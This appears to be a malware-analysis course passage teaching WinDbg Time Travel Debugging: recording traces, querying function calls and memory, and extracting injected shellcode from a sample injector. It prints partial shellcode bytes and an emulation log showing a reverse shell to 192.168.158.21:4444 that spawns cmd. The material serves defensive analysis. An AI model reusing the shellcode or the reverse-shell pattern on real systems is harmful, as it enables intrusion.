= [0x2]    - 0x1977f623b00 : "C:\WINDOWS\System32\KERNELBASE.dll"    - 0x7ffd986f0000    - 0x7ffd98748e00    =
= [0x3]    - 0x1977f623760 : "C:\WINDOWS\System32\msvcrt.dll"        - 0x7ffd99790000    - 0x7ffd99797850    =
= [0x4]    - 0x1977f625a10 : "C:\WINDOWS\System32\combase.dll"       - 0x7ffd9a680000    - 0x7ffd9a773d80    =
= [0x5]    - 0x1977f626430 : "C:\WINDOWS\System32\ucrtbase.dll"      - 0x7ffd98df0000    - 0x7ffd98e06110    =
= [0x6]    - 0x1977f6269b0 : "C:\WINDOWS\System32\RPCRT4.dll"        - 0x7ffd99030000    - 0x7ffd99090db0    =
= [0x7]    - 0x1977f620000 : ""                                      - 0x0               - 0x0               =
==============================================================================================================

```


# Time Travel Debugging (TTD)

[Time Travel Debugging (TTD)](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/time-travel-debugging-overview) is an advanced feature in modern debugging tools, particularly useful for dynamic analysis and forensics. It enables the recording of a process's execution, allowing later inspection of its state at different points in time. Essentially, this technology provides a way to navigate through a program’s execution timeline, enabling `time travel` in debugging. Let's explore how WinDbg leverages this powerful capability throughout this section.


<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the target (VM), we can locate the samples and tools at the following paths:</u>

- **Trace01.run Sample**: `C:\Tools\windbg-module\Trace01.run`

**Note**: WinDbg shortcut is placed on the desktop in the target (VM).


---

## Recording a Process Execution Trace:

To launch a TTD debugging session, we start with the following steps:

 1. Navigate to File -> Launch Executable (Advanced)
 2. Specify the process you wish to debug
 3. Select "Record with Time Travel Debugging"
 4. Click "Configure and Record"

![Debugging interface showing "Launch executable (advanced)" with Time Travel Debugging enabled. Executable path is specified, with options for arguments, start directory, and target architecture.](images/module-300-026.png)

Unlike traditional debugging, where we step through code interactively, TTD records the entire process execution from start to finish, meticulously capturing all events that occur during execution. This is achieved through DLLs injected by the debugger into the target process, which set various [function hooks](https://www.vmray.com/glossary/hooking/) and [Instrumentation Callbacks](https://www.codeproject.com/Articles/543542/Windows-x64-System-Service-Hooks-and-Advanced-Debu) to intercept all process activity throughout its runtime.

This recording is stored in a `.run` file, and we must specify the save location.

![Configure recording dialog with save location set to "C:\Users\admin\Documents." Option to record subset of execution. Warning: Recorded processes will terminate when recording ends. Record and Cancel buttons available.](images/module-300-025.png)

Then, simply wait for the tool to execute the process and capture all the necessary information for a classic debugging session, now enhanced with time travel capabilities:

![Recording dialog showing process path "C:\Users\admin\source\repos\htb_exp1\x64\Debug\htb_exp1.exe" with detailed recording command. Options to "Stop and Debug" or "Cancel."](images/module-300-024.png)

Once the recording is complete, the debugger grants control at the process initialization stage, which represents the initial state of the execution. From here, we can review the entire process execution history and analyze the state of the process at any point in time.

![Debugger interface with command output, timelines, and disassembly. Displays path validation, module loads, and disassembly at address @$scopeip. Options for adding timelines and following instructions.](images/module-300-023.png)

---

## TTD Commands

Once we have our TTD debugging session started, four new TTD-related commands are added to our tooling:

| Command   | Description                                                                                         |
|-----------|-----------------------------------------------------------------------------------------------------|
| `p`      | Use the p (Step) command to step forward in a TTD trace.                              |
| `p-`      | Performs a reverse "step backward": Does the same as `p` but backward, i.e., doesn't enter function calls.                                       |
| `g-`      | Performs an "execution back" to move backward in execution, as opposed to `g`, which performs an "execution forward". |
| `t-`      | Performs a reverse "step into", i.e., same as `t` but backward.                                           |
| `!tt AA:BB` | Performs a time travel to a specified Time Travel Position within the execution flow. A position is identified by `AA:BB`, where `AA` indicates a "checkpoint", this number changes when a significant new state is reached (e.g. System call, thread context switch, etc.). `BB` represents a specific instruction within this checkpoint. The higher is `BB`, the further along in execution we are.|

Let's play around with these commands to familiarize ourselves with them. In the following example, we move forward one instruction at a time with `p` and move backward with `p-`:

```shell
0:000> p
Time Travel Position: D:1
ntdll!LdrInitializeThunk+0x2:
00007ffb`4ac44402 4883ec20        sub     rsp,20h

0:000> p
Time Travel Position: D:2
ntdll!LdrInitializeThunk+0x6:
00007ffb`4ac44406 488bd9          mov     rbx,rcx

0:000> p
Time Travel Position: D:3
ntdll!LdrInitializeThunk+0x9:
00007ffb`4ac44409 e81a000000      call    ntdll!LdrpInitialize (00007ffb`4ac44428)

0:000> p-
Time Travel Position: D:2
ntdll!LdrInitializeThunk+0x6:
00007ffb`4ac44406 488bd9          mov     rbx,rcx

0:000> p-
Time Travel Position: D:1
ntdll!LdrInitializeThunk+0x2:
00007ffb`4ac44402 4883ec20        sub     rsp,20h
```

The same can be done with `t` and `t-`:

```shell
0:000> t
Time Travel Position: D:3
ntdll!LdrInitializeThunk+0x9:
00007ffb`4ac44409 e81a000000      call    ntdll!LdrpInitialize (00007ffb`4ac44428)

0:000> t
Time Travel Position: D:4
ntdll!LdrpInitialize:
00007ffb`4ac44428 48895c2408      mov     qword ptr [rsp+8],rbx ss:000000d9`2a8ff8c0=0000000000000000

0:000> t
Time Travel Position: D:5
ntdll!LdrpInitialize+0x5:
00007ffb`4ac4442d 57              push    rdi

0:000> t-
Time Travel Position: D:4
ntdll!LdrpInitialize:
00007ffb`4ac44428 48895c2408      mov     qword ptr [rsp+8],rbx ss:000000d9`2a8ff8c0=0000000000000000

0:000> t-
Time Travel Position: D:3
ntdll!LdrInitializeThunk+0x9:
00007ffb`4ac44409 e81a000000      call    ntdll!LdrpInitialize (00007ffb`4ac44428)
```

As long as no breakpoint is set and the debugger does not interrupt execution, `g` will take us directly to the end of the process execution (system call to `NtTerminateProcess`), while `g-` will take us back to the very beginning of process initialization, i.e., to `LdrInitializeThunk`:

```shell
0:000> g-
<SNIP>
TTD: Start of trace reached.
Time Travel Position: C:0
ntdll!LdrInitializeThunk:
00007ffb`4ac44400 4053            push    rbx


0:000> g
<SNIP>
TTD: End of trace reached.
(5b18.1c68): Break instruction exception - code 80000003 (first/second chance not available)

Time Travel Position: 165:0
ntdll!NtTerminateProcess+0x12:
00007ffb`4ac70922 0f05            syscall
```

We can also experiment navigating through various stages of execution with the `!tt` command and Time Travel Positions:

```shell
0:000> !tt 13:1C
Setting position: 13:1C
(17ac.9a40): Break instruction exception - code 80000003 (first/second chance not available)
Time Travel Position: 13:1C
ntdll!LdrInitializeThunk+0xe:
00007ffb`4ac4440e b201            mov     dl,1

0:000> !tt D:3
Setting position: D:3
(17ac.9a40): Break instruction exception - code 80000003 (first/second chance not available)
Time Travel Position: D:3
ntdll!LdrInitializeThunk+0x9:
00007ffb`4ac44409 e81a000000      call    ntdll!LdrpInitialize (00007ffb`4ac44428)
```

In addition to these new commands, a new object will appear within the built-in first-degree debugger variables, called `TTD`. This attribute will group all the utilities that will be useful for retrieving and aggregating data from the process execution record:

```shell
0:000> dx @$cursession
@$cursession                 : Time Travel Debugging: C:\Users\admin\Documents\htb_exp113.run
    Processes       
    Id               : 0
    Diagnostics     
    TTD               <---- New Object
    OS              
    Devices         
    Attributes     

0:000> dx @$curprocess
@$curprocess                 : PE-Injector.exe [Switch To]
    Name             : PE-Injector.exe
    Id               : 0x480
    Index            : 0x0
    Handle           : 0x1
    Threads         
    Modules         
    Environment     
    TTD                <----        
    Attributes      
    Devices         
    Io     

0:000> dx @$curthread
@$curthread                 [Switch To]
    Id               : 0xb8ac
    Index            : 0x0
    Stack           
    Registers       
    Environment     
    TTD                 <----  
```

Let's take a closer look at what this new attribute adds to `@$cursession`:

```shell
0:000> dx @$cursession.TTD

    Calls            [Returns call information from the trace for the specified set of methods: TTD.Calls("module!method1", "module!method2", ...) For example: dx @$cursession.TTD.Calls("user32!SendMessageA")]
    Memory           [Returns memory access information for specified address range: TTD.Memory(startAddress, endAddress [, "rwec"])]
    MemoryForPositionRange [Returns memory access information for specified address range and position range: TTD.MemoryForPositionRange(startAddress, endAddress [, "rwec"], minPosition, maxPosition)]
    PinObjectPosition [Pins an object to the given time position: TTD.PinObjectPosition(obj, pos)]
    AsyncQueryEnabled : false
    RichQueryTypesEnabled : true
    DefaultParameterCount : 0x4
    Data             : Normalized data sources based on the contents of the time travel trace
    Utility          : Methods that can be useful when analyzing time travel traces	
```

---

## Functions Calls

`@$cursession.TTD.Calls` groups all function calls made during the entire process execution. Function call tracing in Time Travel Debugging (TTD) is crucial for dynamic analysis and forensic investigations, as it provides a granular view of an application's execution. By meticulously recording every function call and its interactions, TTD enables us to trace the exact flow of execution and data manipulation, revealing how a process operates.

LINQ methods can be used to count the number of calls to a specific function. In the following case, we're counting calls to `NtAllocateVirtualMemory`:

```shell
0:000> dx @$cursession.TTD.Calls("ntdll!NtAllocateVirtualMemory").Count(),d

[...] : 50 [Type: int]
```

To view detailed information about these calls ordered by their start time, we can use `TTD.Calls` along with the LINQ `OrderBy` method. We're ordering by the `TimeStart` of each call. Note that `TimeStart` is essentially a Time Travel Position, representing the timestamp when the function call started:

```shell
0:000> dx -r2 @$cursession.TTD.Calls("ntdll!NtAllocateVirtualMemory").OrderBy(t => t.TimeStart)

    [0x0]           
        EventType        : 0x0
        ThreadId         : 0x9ec8
        UniqueThreadId   : 0x2
        TimeStart        : 1B:1A5 [Time Travel]
        TimeEnd          : 1D:1 [Time Travel]
        Function         : ntdll!NtAllocateVirtualMemory
        FunctionAddress  : 0x7ffe4f36d850
        ReturnAddress    : 0x7ffe4f2de715
        ReturnValue      : 0x0
        Parameters      
        SystemTimeStart  : mercredi 24 juillet 2024 23:20:14.80
        SystemTimeEnd    : mercredi 24 juillet 2024 23:20:14.88
    [0x1]           
        EventType        : 0x0
        ThreadId         : 0x9ec8
        UniqueThreadId   : 0x2
        TimeStart        : 1D:263A [Time Travel]
        TimeEnd          : 1F:1 [Time Travel]
        Function         : ntdll!NtAllocateVirtualMemory
        FunctionAddress  : 0x7ffe4f36d850
        ReturnAddress    : 0x7ffe4cfee5c8
        ReturnValue      : 0x0
        Parameters      
        SystemTimeStart  : mercredi 24 juillet 2024 23:20:14.88
        SystemTimeEnd    : mercredi 24 juillet 2024 23:20:14.88
    <SNIP>
```

For each function call, we'll find attributes such as the ID of the thread that triggered the call, the start and end timestamps, the function address, the return address, and its return value. We can retrieve the function parameters separately as follows:

```shell
0:000> dx -r1 @$cursession.TTD.Calls("ntdll!NtAllocateVirtualMemory").OrderBy(t => t.TimeStart).First().Parameters

    [0x0]            : 0xffffffffffffffff
    [0x1]            : 0x55a3d7e4a0
    [0x2]            : 0x0
    [0x3]            : 0x55a3d7e548	
```

`TTD.Calls` accepts wildcards, allowing us to search for all function calls containing a particular expression or starting with that expression. In the following example, we want to retrieve all calls to functions belonging to `kernelbase.dll` that start with the string "Virtual". We can see that there has been a call to `VirtualAlloc` and another to `VirtualQueryEx`:

```shell
0:000> dx -r2 @$cursession.TTD.Calls("kernelbase!Virtual*")

	[0x0]           
        EventType        : 0x0
        ThreadId         : 0x874
        UniqueThreadId   : 0x2
        TimeStart        : 19:1BB3 [Time Travel]
        TimeEnd          : 1B:7 [Time Travel]
        Function         : KERNELBASE!VirtualQueryEx
        FunctionAddress  : 0x7ffd98760c80
        ReturnAddress    : 0x7ffd98760bb2
        ReturnValue      : 0x30
        Parameters      
        SystemTimeStart  : dimanche 28 juillet 2024 19:35:18.776
        SystemTimeEnd    : dimanche 28 juillet 2024 19:35:18.776
    [0x1]           
        EventType        : 0x0
        ThreadId         : 0x874
        UniqueThreadId   : 0x2
        TimeStart        : 22E:1A45 [Time Travel]
        TimeEnd          : 230:7 [Time Travel]
        Function         : KERNELBASE!VirtualAlloc
        FunctionAddress  : 0x7ffd98756710
        ReturnAddress    : 0x7ff7433a52d1
        ReturnValue      : 0x16a685f0000
        Parameters      
        SystemTimeStart  : dimanche 28 juillet 2024 19:35:20.229
        SystemTimeEnd    : dimanche 28 juillet 2024 19:35:20.229		
```

We aim to retrieve all function calls from `kernelbase.dll` that contain the string "Thread" in their names:

```shell
0:000> dx -r2 @$cursession.TTD.Calls("kernelbase!*Thread*")

	[0x0]           
        EventType        : 0x0
        ThreadId         : 0x874
        UniqueThreadId   : 0x2
        TimeStart        : 14E:D80 [Time Travel]
        TimeEnd          : 14E:E1D [Time Travel]
        Function         : KERNELBASE!DisableThreadLibraryCalls
        FunctionAddress  : 0x7ffd98766dd0
        ReturnAddress    : 0x7ffd99635a7d
        ReturnValue      : 0x1
        Parameters      
        SystemTimeStart  : dimanche 28 juillet 2024 19:35:18.870
        SystemTimeEnd    : dimanche 28 juillet 2024 19:35:18.870
    [0x1]           
        EventType        : 0x0
        ThreadId         : 0x874
        UniqueThreadId   : 0x2
        TimeStart        : 88A:D5F [Time Travel]
        TimeEnd          : 88A:D60 [Time Travel]
        Function         : KERNELBASE!UnRegisterThreadForPauseInjection
        FunctionAddress  : 0x7ffd98775e50
        ReturnAddress    : 0x7ffd9878a7fe
        ReturnValue      : 0x7ffd98775e50
        Parameters      
        SystemTimeStart  : dimanche 28 juillet 2024 19:35:41.583
        SystemTimeEnd    : dimanche 28 juillet 2024 19:35:41.583	
```

---

## Memory Accesses

`@$cursession.TTD.Memory` allows us to interact with the memory state of a process within its execution record. In the following example, we want to obtain all instances of access to the memory space between the addresses `0x7ffd9a749d03` and `0x7ffd9a749d03`+`0x1000`. The parameter `e` specifies that we want to retrieve execution accesses. We can also specify `w` for write accesses and `r` to list read accesses:

```shell
0:000> dx -g @$cursession.TTD.Memory(0x7ffd9a749d03, 0x7ffd9a749d03+0x1000, "e")

==============================================================================================================================================================================================================================================================================
=           = (+) EventType = (+) ThreadId = (+) UniqueThreadId = (+) TimeStart = (+) TimeEnd  = (+) AccessType = (+) IP            = (+) Address       = (+) Size = (+) Value         = (+) SystemTimeStart                      = (+) SystemTimeEnd                        =
==============================================================================================================================================================================================================================================================================
= [0x0]     - 0x1           - 0xb8ac       - 0x2                - 29A:D4B       - 29A:D4B      - Execute        - 0x7ffd9a749d03    - 0x7ffd9a749d03    - 0x5      - 0x441f0f          - dimanche 28 juillet 2024 11:56:03.871    - dimanche 28 juillet 2024 11:56:03.871    =
= [0x1]     - 0x1           - 0xb8ac       - 0x2                - 29A:D4C       - 29A:D4C      - Execute        - 0x7ffd9a749d08    - 0x7ffd9a749d08    - 0x7      - 0x158838948       - dimanche 28 juillet 2024 11:56:03.871    - dimanche 28 juillet 2024 11:56:03.871    =
= [0x2]     - 0x1           - 0xb8ac       - 0x2                - 29A:D4D       - 29A:D4D      - Execute        - 0x7ffd9a749d0f    - 0x7ffd9a749d0f    - 0x2      - 0x15eb            - dimanche 28 juillet 2024 11:56:03.871    - dimanche 28 juillet 2024 11:56:03.871    =
= [0x3]     - 0x1           - 0xb8ac       - 0x2                - 29A:D4E       - 29A:D4E      - Execute        - 0x7ffd9a749d26    - 0x7ffd9a749d26    - 0x8      - 0x158bb8348       - dimanche 28 juillet 2024 11:56:03.871    - dimanche 28 juillet 2024 11:56:03.871    =
= [0x4]     - 0x1           - 0xb8ac       - 0x2                - 29A:D4F       - 29A:D4F      - Execute        - 0x7ffd9a749d2e    - 0x7ffd9a749d2e    - 0x2      - 0x374             - dimanche 28 juillet 2024 11:56:03.871    - dimanche 28 juillet 2024 11:56:03.871    =
	<SNIP>
```

---

### Heap Operations

`@$cursession.TTD.Data.Heap()` provides information about heap-related operations that occurred during the recorded process execution. It allows us to enumerate and inspect heap memory operations, such as allocations and deallocations, throughout the entire process execution record.

```shell
0:000>  dx -r2 @$cursession.TTD.Data.Heap()

	[0x0]            : [object Object]
        Action           : Alloc
        Heap             : 0x20b0a880000
        Address          : 0x20b0a887cc0
        Size             : 0x58
        Flags            : 0x8
        TimeStart        : F:420 [Time Travel]
        TimeEnd          : F:797 [Time Travel]
    [0x1]            : [object Object]
        Action           : Alloc
        Heap             : 0x20b0a880000
        Address          : 0x20b0a88a500
        Size             : 0x88
        Flags            : 0x8
        TimeStart        : F:7DF [Time Travel]
        TimeEnd          : F:9D8 [Time Travel]
    [0x2]            : [object Object]
        Action           : Alloc
        Heap             : 0x20b0a880000
        Address          : 0x20b0a88bee0
        Size             : 0x790
        Flags            : 0x8
        TimeStart        : F:A3B [Time Travel]
        TimeEnd          : F:E83 [Time Travel]
    <SNIP>
```

---

## TTD Timelines

The Timeline View in WinDbg is a feature specific to Time Travel Debugging (TTD) that provides a visual representation of the recorded process execution. It allows us to navigate through different points in time within our program's execution, giving us a chronological overview of the various events.

The Timeline view can be enabled from "View" -> "Timelines":

![Toolbar with icons for Registers, Memory, Stack, Disassembly, Threads, Breakpoints, Logs, Notes, and Timelines. Timelines is highlighted.](images/module-300-032.png)

The Timeline View provides a timeline bar that represents the sequence of events from the start to the end of the recorded execution. We can click and drag along this timeline to move forward or backward in the execution, making it easy to navigate to specific points of interest.

Each point on the timeline is associated with a timestamp (i.e., a Time Travel Position), giving us a precise indication of when each event occurred. This helps in understanding the temporal sequence and duration of various operations within a process.

![Timelines panel with options to zoom and add bookmarks. No exceptions found. Option to "Add timeline" is available.](images/module-300-031.png)

---

### Functions Calls

As we did earlier with TTD-related commands, we now want to search for all calls to the `NtAllocateVirtualMemory` system call, but this time using the Timeline View. To do so, click on "Add timeline" and select "Function Calls" as the timeline type:

![Add new timeline dialog with "Function Calls" selected. Function search string is "ntdll!NtAllocateVirtualMemory." Options for Start Location and End Location are checked. Add and Cancel buttons available.](images/module-300-030.png)

We now have a temporal view of all the invocations made to `NtAllocateVirtualMemory`:

![Timelines panel showing events for "ntdll!NtAllocateVirtualMemory." Tooltip displays clock time 23:20:14, no named parameters, and return value 0x0. Options to zoom and add bookmarks. No exceptions found.](images/module-300-029.png)

`NtAllocateVirtualMemory` is a system call that is heavily used by various higher-level APIs, so we can see that there have been several calls to this function. Let's continue by searching for all function calls contained in the `kernelbase.dll` module whose names include the string "Virtual".

![Add new timeline dialog with "Function Calls" selected. Function search string is "Kernelbase!Virtual." Start Location and End Location options are checked. Add and Cancel buttons available.](images/module-300-028.png)

In the view, we obtain all the calls made to functions in the `kernelbase` module whose names contain the expression "Virtual", including the `VirtualProtect` function. We can observe that the call to `VirtualProtect` occurred towards the end of the program's execution in the example below:

![Timelines panel showing events for "ntdll!NtAllocateVirtualMemory" and "KERNELBASE!VirtualProtect." Tooltip displays clock time 23:20:15, no named parameters, and return value 0x1. Options to zoom and add bookmarks. No exceptions found.](images/module-300-027.png)

---

### Memory Accesses

Let's now search, as we did previously with `TTD.Memory`, for all memory accesses that have occurred within a given memory range. We will choose to search for all write accesses made to the PEB. First, we retrieve the start and end addresses of the PEB:

```shell
0:000> ? @$peb
Evaluate expression: 556999356416 = 00000081`afbfb000

0:000> dx sizeof(_PEB)
sizeof(_PEB)     : 0x2c8

0:000> ? 00000081`afbfb000 + 0x2c8
Evaluate expression: 556999357128 = 00000081`afbfb2c8
```

We then specify that we want to display the write accesses that occurred within this range:

![Add new timeline dialog with "Memory Accesses" selected. Start Address is 00000081afbfb000, End Address is 00000081afbfb2c8. Access Type is set to Write. Add and Cancel buttons available.](images/module-300-035.png)

After a brief search, we obtain a temporal view of the timestamps during which a write to the PEB occurred:

![Timelines panel showing a memory write event at address 0x00000081afbfb000. Tooltip displays clock time 10:28:57 and value 0x13. Options to zoom and add bookmarks. No exceptions found.](images/module-300-034.png)

Clicking on one of these timestamps will take us to the point in time where the write operation occurred. In this case, it is the `ntdll!RtlSetBits` function that is responsible for the write access to the PEB:

![Debugger interface with command output, timelines, disassembly, and stack. Memory write event at 0x00000081afbfb000shown in timelines. Disassembly highlightsntdll!RtlSetBits+0x5b. Registers and stack details displayed. No exceptions found.](images/module-300-033.png)


# Payload Extraction with TTD

In this section, we'll explore how Time Travel Debugging (TTD) can be used to analyze and extract the payload of a code injector.  

First, we'll revisit the local code injector examined in the ``Inspecting a Local Code Injection`` section to demonstrate how TTD simplifies dynamic analysis and facilitates payload extraction. Next, we'll analyze a reflective PE injector that retrieves its payload from a remote server, leveraging heap allocation records to pinpoint the injection site and extract the injected PE.

---

## Extracting Shellcode from a Local Injector

We'll analyze the same local shellcode injector previously examined (`LocalInject.exe`), where the injection was detected through the thread's stack frames. This time, we'll use TTD to identify the injection and extract the injected payload for further analysis. We'll launch the executable (Advanced) and specify the process (i.e., `LocalInject.exe`) to debug. Then, we can select "Record with Time Travel Debugging" and click "Configure and Record". 


<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the target (VM), we can locate the samples and tools at the following paths:</u>

- **LocalInject.exe Sample**: `C:\Tools\windbg-module\LocalInject.exe`
- **Reflective-PE-Injector Trace**: `C:\Tools\windbg-module\PE-Injector.run`
- **Exercise Trace File**: `C:\Tools\windbg-module\SneakyInjector16.run`
- **SpeakEasy**: `C:\Program Files\Python312\Scripts\speakeasy.exe`
- **PE-Bear**: `C:\Tools\PE-bear\PE-bear.exe`


**Note**: WinDbg shortcut is placed on the desktop in the target (VM).

In a typical shellcode injector, a memory region with `RWX` (Read, Write, Execute) permissions is allocated. One of the functions that facilitate memory allocation and protection settings is `VirtualAlloc`. Therefore, we can search for all calls to functions starting with `VirtualAlloc` that assign `RWX` protections to the allocated memory space.

Following the [Win32 API Documentation](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc), `VirtualAlloc` takes four parameters:

```c
LPVOID VirtualAlloc(
  [in, optional] LPVOID lpAddress,
  [in]           SIZE_T dwSize,
  [in]           DWORD  flAllocationType,
  [in]           DWORD  flProtect
);
```

Therefore, we'll focus on the fourth parameter (third if counting from zero) to identify `VirtualAlloc` calls that allocate memory with `RWX` protections. According to the [Microsoft documentation](https://learn.microsoft.com/en-us/windows/win32/memory/memory-protection-constants), `PAGE_EXECUTE_READWRITE` corresponds to `0x40`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note that a region with <code>PAGE_EXECUTE_READWRITE</code> protection is always considered suspicious, but a code injector can very well fluctuate the protections, such as switching from <code>PAGE_READWRITE</code> for writing to <code>PAGE_EXECUTE_READ</code> for code execution. In the following example, we keep things very simple, but it's important to be aware of these fluctuating tricks.</p>
    </div>
</div>

We can then use the `Where` method to filter `VirtualAlloc` calls where the fourth parameter is set to `0x40`:

```shell
0:000> dx -r2 @$cursession.TTD.Calls("KERNELBASE!VirtualAlloc*").Where(f => f.Parameters[3] == 0x40)

    [0x0]           
        EventType        : 0x0
        ThreadId         : 0x5bf8
        UniqueThreadId   : 0x2
        TimeStart        : 1C3:19F3 [Time Travel]
        TimeEnd          : 1C5:7 [Time Travel]
        Function         : KERNELBASE!VirtualAlloc
        FunctionAddress  : 0x7ffc42d74400
        ReturnAddress    : 0x7ff6e3fc52d1
        ReturnValue      : 0x23c9ed40000
        Parameters      
        SystemTimeStart  : samedi 6 juillet 2024 14:08:36.478
        SystemTimeEnd    : samedi 6 juillet 2024 14:08:36.478
```


According to the [Microsoft Documentation on VirtualAlloc](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc#return-value): *"If the function succeeds, the return value is the base address of the allocated region of pages."*  

Thus, the value retrieved via `ReturnValue`, which represents the return value of `VirtualAlloc` at the time of the call, corresponds to the base address of the allocated virtual memory block.

```shell
0:000> dx -r2 @$cursession.TTD.Calls("KERNELBASE!VirtualAlloc").Where(f => f.Parameters[3] == 0x40).Select(f => f.ReturnValue)
              
    [0x0]            : 0x23c9ed40000
```

Now that we have the base address of the allocated space, our next step is to observe what happens within this region and determine what data it holds over time. We will use `TTD.Memory` to examine the write operations performed on this allocated space. However, we also need to determine its size, which can be extracted from another parameter of the `VirtualAlloc` function—specifically, the `dwSize` parameter. Let's retrieve all the function parameters:

```shell
0:000> dx -r2 @$cursession.TTD.Calls("KERNELBASE!VirtualAlloc").Where(f => f.Parameters[3] == 0x40).Select(f => f.Parameters)

    [0x0]           
        [0x0]            : 0x0
        [0x1]            : 0x1cd
        [0x2]            : 0x1000
        [0x3]            : 0x40
```

The allocated memory block has a size of `0x1CD` bytes. We can now construct a query to list the write operations within the memory space ranging from `0x23c9ed40000` to `0x23c9ed40000 + 0x1CD`. Additionally, we will display the values written by each write operation:

```shell
0:000> dx -g @$cursession.TTD.Memory(0x0000023c`9ed40000, 0x0000023c`9ed401cd, "w").OrderBy(t => t.TimeStart).Select(f => new {AccessType = f.AccessType, Address = f.Address, Value = f.Value})

=========================================================================
=           = (+) AccessType = (+) Address      = (+) Value             =
=========================================================================
= [0x0]     - Write          - 0x23c9ed40020    - 0xb70f4850728b4820    =
= [0x1]     - Write          - 0x23c9ed40040    - 0x8b20528b48514152    =
= [0x2]     - Write          - 0x23c9ed40060    - 0x56e3d0014920408b    =
= [0x3]     - Write          - 0x23c9ed40080    - 0x244c034cf175e038    =
= [0x4]     - Write          - 0x23c9ed400a0    - 0x14888048b41d001     =
= [0x5]     - Write          - 0x23c9ed400c0    - 0xff57e9128b485a59    =
= [0x6]     - Write          - 0x23c9ed400e0    - 0x2bc49e5894900       =
= [0x7]     - Write          - 0x23c9ed40100    - 0x41590000010168ea    =
= [0x8]     - Write          - 0x23c9ed40130    - 0xf98948e2894c5841    =
= [0x9]     - Write          - 0x23c9ed40120    - 0xdf0feaba41c18948    =
= [0xa]     - Write          - 0x23c9ed40140    - 0x4900000240c48148    =
= [0xb]     - Write          - 0x23c9ed40150    - 0xe289485041504100    =
= [0xc]     - Write          - 0x23c9ed40160    - 0x44c766fce2504159    =
= [0xd]     - Write          - 0x23c9ed40170    - 0x56e689486800c618    =
= [0xe]     - Write          - 0x23c9ed40180    - 0x4dc8ff495041c0ff    =
= [0xf]     - Write          - 0x23c9ed40190    - 0xd23148d5ff863fcc    =
= [0x10]    - Write          - 0x23c9ed401b0    - 0x63c28c48348d5ff     =
= [0x11]    - Write          - 0x23c9ed401a0    - 0xb5f0bbd5ff601d87    =
= [0x12]    - Write          - 0x23c9ed401ad    - 0xc48348d5ff9dbd95    =
= [0x13]    - Write          - 0x23c9ed401bd    - 0x6a6f721347bb0575    =
= [0x14]    - Write          - 0x23c9ed40010    - 0x528b4865d2314856    =
= [0x15]    - Write          - 0x23c9ed40000    - 0xc0e8f0e48348fc      =
=========================================================================
```

A total of `21` write accesses occurred within this space, likely copying what appears to be the shellcode's `opcodes` into the allocated region. Let's retrieve the last write access and time travel to its corresponding timestamp:

```shell
0:000> dx -r1 @$cursession.TTD.Memory(0x0000023c`9ed40000, 0x0000023c`9ed401cd, "w").OrderBy(t => t.TimeStart).Select(f => new {TimeStart = f.TimeStart, AccessType = f.AccessType, Address = f.Address}).OrderBy(t => t.TimeStart).Last()

    TimeStart        : 1C5:54 [Time Travel]
    AccessType       : Write
    Address          : 0x23c9ed40000

0:000> !tt 1C5:54
Setting position: 1C5:54
```

Now that we are positioned just before the last write operation let's step forward using `p` and observe which function or instruction is responsible for this write access:

```shell
(888.5bf8): Break instruction exception - code 80000003 (first/second chance not available)
Time Travel Position: 1C5:54
VCRUNTIME140D!memcpy+0x2f6:
00007ffb`f2a4ff06 c5fe7f00        vmovdqu ymmword ptr [rax],ymm0 ds:0000023c`9ed40000=00

0:000> p
Time Travel Position: 1C5:55
VCRUNTIME140D!memcpy+0x2fa:
00007ffb`f2a4ff0a c5f877          vzeroupper

0:000> p
Time Travel Position: 1C5:56
VCRUNTIME140D!memcpy+0x2fd:
00007ffb`f2a4ff0d c3              ret
```

It is the `memcpy` function that copies the data into this memory block.

Now that the last write operation has concluded (we've reached `ret`), let's examine the data contained in the previously allocated memory space with the base address `0x23c9ed40000`.

![Debugger interface with command output and memory view. Memory address 0x23c9ed40000 is displayed with hex values and ASCII representation. Time Travel Position is 1C5:54, showing memory write access.](images/module-300-036.png)

We'll dump the contents of this memory block into a dump file using `.writemem`. We will specify the starting address from which the dump should be made and the size of the bytes to dump:

```shell
0:000> .writemem C:\Dumps\InjectedBytes.dmp 0x23c9ed40000 L1cd
```

Once we have our dump file, we can use `speakeasy` to analyze it:

```shell
C:\Tools>speakeasy -t InjectedBytes.dmp -r -a x64
* exec: shellcode
0x10fe: 'kernel32.LoadLibraryA("ws2_32")' -> 0x78c00000
0x110f: 'ws2_32.WSAStartup(0x101, 0x1203e08)' -> 0x0
0x112b: 'ws2_32.WSASocketA("AF_INET", "SOCK_STREAM", 0x0, 0x0, 0x0, 0x0)' -> 0x4
0x1140: 'ws2_32.connect(0x4, "192.168.158.21:4444", 0x10)' -> 0x0
0x1195: 'kernel32.CreateProcessA(0x0, "cmd", 0x0, 0x0, 0x1, 0x0, 0x0, 0x0, 0x1203f38, 0x1203f20)' -> 0x1
0x11a5: 'kernel32.WaitForSingleObject(0x220, 0xffffffffffffffff)' -> 0x0
0x11b2: 'kernel32.GetVersion()' -> 0x1db10106
0x11cc: 'kernel32.ExitProcess(0x0)' -> 0x0
* Finished emulating
```

We can also upload it to [VirusTotal](https://www.virustotal.com/gui/) and review the results of the analysis:

![Security vendors' analysis showing detections like "Generic.ShellCode.Metasploit" and "Python:Elf-A [Expl]" from ALYac, Avast, BitDefender, and others. Includes labels like "Detected" and "Malware."](images/module-300-038.png)

The analysis of the file indicates that a Metasploit shellcode is present in the executable, deeming the executable suspicious.

---

## Payload Extraction from Reflective PE Injector (by Leveraging Heap Records)

In the following example, we will demonstrate how heap allocation records can help detect a code injection technique that involves loading a PE-format image into memory and executing it directly from there. This technique is commonly referred to as `Reflective Loading`.

